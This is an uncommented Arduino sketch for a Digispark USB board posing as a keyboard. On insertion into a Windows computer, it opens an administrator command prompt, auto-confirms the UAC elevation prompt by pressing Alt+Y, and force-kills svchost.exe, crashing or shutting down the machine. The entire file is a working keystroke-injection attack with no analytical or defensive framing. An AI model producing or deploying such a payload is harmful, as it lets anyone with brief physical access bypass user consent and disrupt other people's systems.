#include "DigiKeyboard.h"

void setup() {
  DigiKeyboard.sendKeyStroke(0);
  DigiKeyboard.delay(500);
  
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(500);
  
  DigiKeyboard.print("cmd");
  DigiKeyboard.delay(500);
  
  DigiKeyboard.sendKeyStroke(KEY_ENTER, MOD_CONTROL_LEFT | MOD_SHIFT_LEFT);
  DigiKeyboard.delay(1500);
  
  DigiKeyboard.sendKeyStroke(KEY_Y, MOD_ALT_LEFT);
  DigiKeyboard.delay(1000);
  
  DigiKeyboard.print("taskkill /f /im svchost.exe");
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
}

void loop() {
}
